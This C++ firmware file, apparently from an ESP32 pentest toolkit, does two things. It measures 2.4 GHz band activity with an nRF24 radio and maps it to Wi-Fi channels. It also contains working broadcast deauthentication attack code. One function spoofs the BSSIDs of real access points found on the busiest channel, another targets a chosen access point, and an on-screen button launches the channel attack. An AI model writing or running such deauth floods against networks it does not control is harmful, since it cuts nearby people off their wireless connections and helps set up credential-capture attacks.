// 2.4 GHz band spectrum on an nRF24, mapped to Wi-Fi channels 1..13, and
// broadcast deauth of the busiest channel.
//
// The sweep mirrors modules/NRF24/nrf_spectrum.cpp: RPD sampled for each of
// the 80 one-megahertz RF channels, accumulated over several sweeps so a
// single noisy sample does not decide the bar. The Wi-Fi mapping and the
// deauth live here so the on-device menu and the serial commands share one
// implementation.

#include "wt_spectrum.h"
#include "wifi_toolkit.h"

#include <WiFi.h>
#include <esp_wifi.h>
#include <globals.h>

#include "core/display.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "modules/NRF24/nrf_common.h"
#include "modules/wifi/wifi_atks.h"

#define WT_NRF_BINS 80
#define WT_NRF_FULL_SCALE 125
#define WT_MAX_SWEEPS 40

// Defined in modules/wifi/wifi_atks.cpp; upstream has no header declaration.
void wifi_complete_cleanup(bool wait);

// RPD bin i is the 1 MHz carrier at 2400+i MHz.
static bool wtSpectrumBins(uint8_t bins[WT_NRF_BINS], int sweeps) {
    for (int i = 0; i < WT_NRF_BINS; i++) bins[i] = 0;
    if (sweeps < 1) sweeps = 1;
    if (sweeps > WT_MAX_SWEEPS) sweeps = WT_MAX_SWEEPS;

    if (!nrf_start(NRF_MODE_SPI)) return false;

    digitalWrite(bruceConfigPins.NRF24_bus.io0, LOW);
    NRFradio.setAutoAck(false);
    NRFradio.disableCRC();
    NRFradio.setAddressWidth(2);
    const uint8_t noiseAddress[][2] = {
        {0x55, 0x55}, {0xAA, 0xAA}, {0xA0, 0xAA}, {0xAB, 0xAA}, {0xAC, 0xAA}, {0xAD, 0xAA}
    };
    for (uint8_t i = 0; i < 6; ++i) { NRFradio.openReadingPipe(i, noiseAddress[i]); }
    NRFradio.setDataRate(RF24_1MBPS);

    uint32_t acc[WT_NRF_BINS] = {0};
    for (int s = 0; s < sweeps; s++) {
        for (int i = 0; i < WT_NRF_BINS; i++) {
            NRFradio.setChannel(i);
            NRFradio.startListening();
            delayMicroseconds(128);
            NRFradio.stopListening();
            if (NRFradio.testRPD()) acc[i] += WT_NRF_FULL_SCALE;
        }
        vTaskDelay(pdMS_TO_TICKS(1));
    }

    NRFradio.stopListening();
    NRFradio.powerDown();
    digitalWrite(bruceConfigPins.NRF24_bus.io0, HIGH);

    for (int i = 0; i < WT_NRF_BINS; i++) {
        uint32_t averaged = acc[i] / (uint32_t)sweeps;
        bins[i] = (uint8_t)(averaged > WT_NRF_FULL_SCALE ? WT_NRF_FULL_SCALE : averaged);
    }
    return true;
}

// Wi-Fi channel ch (1..13) is centred at 2407 + 5*ch MHz with a 22 MHz wide
// footprint (+-11 MHz). The band is clipped to the 2400..2479 MHz sweep, so
// the top of channel 13 is not measured. The level is the average of its
// bins, 0..100.
static uint8_t wtChannelLevel(const uint8_t bins[WT_NRF_BINS], int channel) {
    int center = 2407 + 5 * channel;
    int low = center - 11;
    int high = center + 11;
    if (low < 2400) low = 2400;
    if (high > 2479) high = 2479;
    if (high < low) return 0;
    uint32_t total = 0;
    int count = high - low + 1;
    for (int mhz = low; mhz <= high; mhz++) total += bins[mhz - 2400];
    return (uint8_t)((total * 100UL) / ((uint32_t)count * WT_NRF_FULL_SCALE));
}

bool wtSpectrumScan(uint8_t levels[WT_SPECTRUM_WIFI_CHANNELS], int sweeps) {
    for (int i = 0; i < WT_SPECTRUM_WIFI_CHANNELS; i++) levels[i] = 0;
    uint8_t bins[WT_NRF_BINS];
    if (!wtSpectrumBins(bins, sweeps)) return false;
    for (int ch = 1; ch <= WT_SPECTRUM_WIFI_CHANNELS; ch++) {
        levels[ch - 1] = wtChannelLevel(bins, ch);
    }
    return true;
}

int wtSpectrumBusiest(const uint8_t levels[WT_SPECTRUM_WIFI_CHANNELS]) {
    int best = 0;
    for (int i = 0; i < WT_SPECTRUM_WIFI_CHANNELS; i++) {
        if (levels[i] != 0 && (best == 0 || levels[i] > levels[best - 1])) best = i + 1;
    }
    return best;
}

// Non-blocking serial line reader for host cancel tokens (e.g. "brkdeauth").
static bool wtPollSerialToken(const char *token, char *buf, size_t bufSize, size_t &len) {
    while (Serial.available()) {
        char ch = (char)Serial.read();
        if (ch == '\n' || ch == '\r') {
            if (len > 0) {
                buf[len] = '\0';
                bool matched = (strcmp(buf, token) == 0);
                len = 0;
                if (matched) return true;
            }
        } else if (len + 1 < bufSize) {
            buf[len++] = ch;
        }
    }
    return false;
}

// Send 3 deauth frames with incrementing 12-bit 802.11 sequence numbers so
// receivers do not drop burst copies as duplicates, counting only ESP_OK TX.
static void wtSendDeauthBurst(uint8_t frame[sizeof(deauth_frame_default)], uint16_t &seq,
                              unsigned long &outFrames) {
    for (int i = 0; i < 3; i++) {
        uint16_t sc = (uint16_t)((seq++ & 0x0FFFU) << 4);
        frame[22] = (uint8_t)(sc & 0xFF);
        frame[23] = (uint8_t)(sc >> 8);
        if (wifiRawTx(WIFI_IF_AP, frame, sizeof(deauth_frame_default)) == ESP_OK) {
            outFrames++;
        }
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}

bool wtDeauthChannel(uint8_t channel, uint16_t seconds, unsigned long &outFrames) {
    outFrames = 0;
    if (channel < 1 || channel > WT_SPECTRUM_WIFI_CHANNELS) return false;
    if (seconds < 1) seconds = 1;
    if (seconds > 120) seconds = 120;

    cleanlyStopWebUiForWiFiFeature();
    // Same bring-up as capture_handshake: a clean driver in APSTA mode with
    // the RU domain and no softAP. Starting a softAP here was what made the
    // command bail out before any frame went out.
    wifi_complete_cleanup(true);
    if (!WiFi.mode(WIFI_MODE_APSTA)) {
        Serial.println("[wt] deauth: WiFi APSTA mode failed");
        return false;
    }
    vTaskDelay(pdMS_TO_TICKS(100));
    wifiAllowFull24GHzBand();
    esp_wifi_set_storage(WIFI_STORAGE_RAM);

    // Collect real BSSIDs on the target channel: deauth frames that claim to
    // come from an actual access point are what makes associated clients
    // reconnect. When the scan finds none (hidden/quiet channel), the frame
    // still goes out with a broadcast BSSID.
    uint8_t targets[16][6];
    int targetCount = 0;
    int nets = WiFi.scanNetworks(false, true);
    for (int i = 0; i < nets && targetCount < 16; i++) {
        if (WiFi.channel(i) != channel) continue;
        const uint8_t *bssid = WiFi.BSSID(i);
        if (bssid == nullptr) continue;
        memcpy(targets[targetCount], bssid, 6);
        targetCount++;
    }
    WiFi.scanDelete();
    Serial.printf("[wt] deauth ch%u: scan nets=%d targets=%d\n", channel, nets, targetCount);

    esp_err_t err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) {
        Serial.printf("[wt] deauth: set_channel(%u): %s\n", channel, esp_err_to_name(err));
        wifi_complete_cleanup(true);
        return false;
    }
    vTaskDelay(pdMS_TO_TICKS(20));

    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    const uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    unsigned long deadline = millis() + (unsigned long)seconds * 1000UL;
    int slot = 0;
    uint16_t seq = 0;
    char brkBuf[24] = {0};
    size_t brkLen = 0;
    while ((long)(millis() - deadline) < 0) {
        if (wtPollSerialToken("brkdeauth", brkBuf, sizeof(brkBuf), brkLen)) break;
        const uint8_t *bssid = targetCount ? targets[slot % targetCount] : broadcast;
        slot++;
        memcpy(&deauth_frame[4], broadcast, 6); // destination: broadcast client
        memcpy(&deauth_frame[10], bssid, 6);    // transmitter / source
        memcpy(&deauth_frame[16], bssid, 6);    // BSSID
        wtSendDeauthBurst(deauth_frame, seq, outFrames);
        vTaskDelay(pdMS_TO_TICKS(2));
    }

    wifi_complete_cleanup(true);
    return true;
}

bool wtDeauthTarget(const uint8_t bssid[6], uint8_t channel, uint16_t seconds, unsigned long &outFrames) {
    outFrames = 0;
    if (bssid == nullptr || channel < 1 || channel > WT_SPECTRUM_WIFI_CHANNELS) return false;
    if (seconds < 1) seconds = 1;
    if (seconds > 120) seconds = 120;

    cleanlyStopWebUiForWiFiFeature();
    wifi_complete_cleanup(true);
    if (!WiFi.mode(WIFI_MODE_APSTA)) {
        Serial.println("[wt] deauthap: WiFi APSTA mode failed");
        return false;
    }
    vTaskDelay(pdMS_TO_TICKS(100));
    wifiAllowFull24GHzBand();
    esp_wifi_set_storage(WIFI_STORAGE_RAM);

    esp_err_t err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) {
        Serial.printf("[wt] deauthap: set_channel(%u): %s\n", channel, esp_err_to_name(err));
        wifi_complete_cleanup(true);
        return false;
    }
    vTaskDelay(pdMS_TO_TICKS(20));

    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    const uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    unsigned long deadline = millis() + (unsigned long)seconds * 1000UL;
    uint16_t seq = 0;
    char brkBuf[24] = {0};
    size_t brkLen = 0;
    while ((long)(millis() - deadline) < 0) {
        if (wtPollSerialToken("brkdeauth", brkBuf, sizeof(brkBuf), brkLen)) break;
        memcpy(&deauth_frame[4], broadcast, 6);
        memcpy(&deauth_frame[10], bssid, 6);
        memcpy(&deauth_frame[16], bssid, 6);
        wtSendDeauthBurst(deauth_frame, seq, outFrames);
        vTaskDelay(pdMS_TO_TICKS(5));
    }

    wifi_complete_cleanup(true);
    return true;
}

// ---------------------------------------------------------------------------
// On-device spectrum screen
// ---------------------------------------------------------------------------

static void wtSpectrumDraw(const uint8_t levels[WT_SPECTRUM_WIFI_CHANNELS], int busiest,
                           const String &status) {
    drawMainBorderWithTitle("WiFi Spectrum");
    tft.setTextSize(FP);
    const int baseY = 98;
    const int maxH = 48;
    for (int i = 0; i < WT_SPECTRUM_WIFI_CHANNELS; i++) {
        int x = 18 + i * 16;
        int h = (int)levels[i] * maxH / 100;
        bool peak = (i + 1 == busiest);
        tft.drawRect(x, baseY - maxH, 12, maxH, TFT_DARKGREY);
        if (h > 0) tft.fillRect(x, baseY - h, 12, h, peak ? TFT_RED : bruceConfig.priColor);
        tft.setTextColor(peak ? TFT_RED : TFT_WHITE, bruceConfig.bgColor);
        tft.drawCentreString(String(i + 1), x + 6, baseY + 1, 1);
    }
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.setCursor(14, 26);
    if (busiest > 0) {
        tft.print("peak ch" + String(busiest) + "  " + String(levels[busiest - 1]) + "%");
    } else {
        tft.print("no activity");
    }
    tft.setCursor(14, 112);
    tft.print(status);
}

void wtSpectrumScreen() {
    uint8_t levels[WT_SPECTRUM_WIFI_CHANNELS] = {0};
    if (!wtSpectrumScan(levels, 12)) {
        displayError("NRF24 not found", true);
        delay(700);
        return;
    }
    SelPress = false;
    EscPress = false;
    unsigned long lastScan = millis();
    bool first = true;
    while (true) {
        if (first || millis() - lastScan >= 400) {
            first = false;
            lastScan = millis();
            if (!wtSpectrumScan(levels, 4)) {
                displayError("NRF24 lost", true);
                delay(700);
                return;
            }
            int busiest = wtSpectrumBusiest(levels);
            wtSpectrumDraw(levels, busiest, "Sel: deauth busiest  Esc: back");
        }
        if (check(EscPress)) break;
        if (check(SelPress)) {
            int busiest = wtSpectrumBusiest(levels);
            if (busiest <= 0) {
                wtSpectrumDraw(levels, 0, "Nothing to deauth");
                delay(500);
                continue;
            }
            wtSpectrumDraw(levels, busiest, "Deauth ch" + String(busiest) + " ...");
            unsigned long frames = 0;
            bool ok = wtDeauthChannel((uint8_t)busiest, 10, frames);
            wtSpectrumDraw(levels, busiest,
                           ok ? "ch" + String(busiest) + " frames " + String(frames) : String("deauth failed"));
            delay(1500);
            SelPress = false;
            lastScan = 0;
        }
        delay(20);
    }
    returnToMenu = true;
}
